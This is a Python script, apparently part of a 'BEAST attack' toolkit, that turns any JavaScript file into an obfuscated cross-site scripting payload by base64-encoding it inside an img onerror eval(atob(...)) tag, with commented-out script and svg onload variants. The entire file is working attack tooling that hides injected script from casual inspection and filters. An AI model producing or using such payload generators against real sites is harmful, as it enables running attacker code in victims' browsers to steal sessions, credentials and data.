#!/usr/bin/env python3
"""
XSS Payload Generator for BEAST Attack Script

This script converts a JavaScript file into a base64-encoded XSS payload
embedded in an image tag using eval(atob(...)) pattern.
"""

import base64
import sys
import os


def generate_xss_payload(js_file_path, output_file=None):
    """
    Generate XSS payload from JavaScript file
    
    Args:
        js_file_path: Path to the JavaScript file
        output_file: Optional output file path (default: print to console)
    
    Returns:
        The generated XSS payload string
    """
    # Read JavaScript file
    try:
        with open(js_file_path, 'r', encoding='utf-8') as f:
            js_content = f.read()
    except FileNotFoundError:
        print(f"Error: File '{js_file_path}' not found", file=sys.stderr)
        sys.exit(1)
    except Exception as e:
        print(f"Error reading file: {e}", file=sys.stderr)
        sys.exit(1)
    
    # Encode to base64
    js_bytes = js_content.encode('utf-8')
    b64_encoded = base64.b64encode(js_bytes).decode('ascii')
    
    # Create XSS payload with image tag
    # Using onerror event to execute JavaScript
    xss_payload = f'<img src=x onerror="eval(atob(\'{b64_encoded}\'))">'
    
    # Alternative payloads (commented out, can be used instead)
    # xss_payload = f'<script>eval(atob("{b64_encoded}"))</script>'
    # xss_payload = f'<svg onload="eval(atob(\'{b64_encoded}\'))"></svg>'
    
    # Output
    if output_file:
        try:
            with open(output_file, 'w', encoding='utf-8') as f:
                f.write(xss_payload)
            print(f"[+] Payload written to: {output_file}")
            print(f"[+] Payload length: {len(xss_payload)} characters")
            print(f"[+] Original JS size: {len(js_content)} bytes")
            print(f"[+] Base64 encoded size: {len(b64_encoded)} bytes")
        except Exception as e:
            print(f"Error writing output file: {e}", file=sys.stderr)
            sys.exit(1)
    else:
        print(xss_payload)
    
    return xss_payload


def main():
    """Main entry point"""
    if len(sys.argv) < 2:
        print("Usage: python gen_payload.py <javascript_file> [output_file]")
        print("\nExample:")
        print("  python gen_payload.py script.js")
        print("  python gen_payload.py script.js payload.txt")
        sys.exit(1)
    
    js_file = sys.argv[1]
    output_file = sys.argv[2] if len(sys.argv) > 2 else None
    
    # Check if input file exists
    if not os.path.isfile(js_file):
        print(f"Error: '{js_file}' is not a valid file", file=sys.stderr)
        sys.exit(1)
    
    generate_xss_payload(js_file, output_file)


if __name__ == '__main__':
    main()
